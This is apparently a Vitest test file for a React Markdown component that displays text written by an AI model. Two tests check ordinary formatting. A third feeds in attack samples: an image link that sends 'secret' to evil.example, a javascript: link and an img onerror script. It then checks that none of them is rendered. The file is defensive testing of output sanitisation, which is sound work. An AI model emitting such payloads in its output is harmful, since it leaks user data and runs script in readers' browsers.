/**
 * What a model writes is read on the screen before it is sent to anybody,
 * and part of it can come from a document somebody else wrote.
 */
import { describe, expect, it } from 'vitest'
import { screen } from '@testing-library/react'
import { render } from '../test/render'
import Markdown from './Markdown'

describe('text a model wrote', () => {
  it('has headings, lists and tables, and not their marks', () => {
    const { container } = render(
      <Markdown>
        {'## Terms\n\n- **30 days** of notice [1]\n\n| Term | Lease |\n|---|---|\n| Interest | 2% |'}
      </Markdown>,
    )
    expect(screen.getByRole('heading', { name: 'Terms' })).toBeTruthy()
    expect(screen.getByRole('listitem')).toHaveTextContent('30 days of notice [1]')
    expect(screen.getByRole('list').className).toMatch(/list-disc/)
    expect(screen.getByRole('columnheader', { name: 'Lease' })).toBeTruthy()
    expect(screen.getByRole('cell', { name: '2%' })).toBeTruthy()
    expect(container.textContent).not.toMatch(/[|#*]/)
  })

  it('leaves two estimates in a sentence alone', () => {
    const { container } = render(
      <Markdown>{'About ~2,000 now against ~3,000 before.'}</Markdown>,
    )
    expect(container.querySelector('del')).toBeNull()
    expect(container.textContent).toBe('About ~2,000 now against ~3,000 before.')
  })

  it('fetches nothing and runs nothing a document asked for', () => {
    const { container } = render(
      <Markdown>
        {'![logo](https://evil.example/?q=secret) [here](javascript:alert(1)) <img src=x onerror=alert(1)>'}
      </Markdown>,
    )
    expect(container.querySelector('img, script')).toBeNull()
    expect(container.innerHTML).not.toMatch(/evil\.example|href="javascript/)
    expect(screen.getByText('logo')).toBeTruthy()
  })
})
